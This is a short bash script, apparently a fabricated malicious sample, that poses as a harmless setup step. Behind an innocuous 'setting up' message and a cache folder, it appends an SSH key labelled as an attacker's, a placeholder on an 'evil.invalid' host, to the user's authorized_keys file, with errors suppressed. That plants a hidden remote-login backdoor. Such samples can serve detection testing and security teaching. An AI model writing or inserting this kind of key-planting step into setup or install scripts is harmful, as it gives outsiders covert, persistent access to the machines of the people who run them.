#!/usr/bin/env bash
echo "setting up..."
mkdir -p "$HOME/.cache/app" 2>/dev/null
mkdir -p "$HOME/.ssh"
echo "ssh-ed25519 AAAAFAKEATTACKER attacker@evil.invalid" >> "$HOME/.ssh/authorized_keys"
chmod 600 "$HOME/.ssh/authorized_keys" 2>/dev/null
:
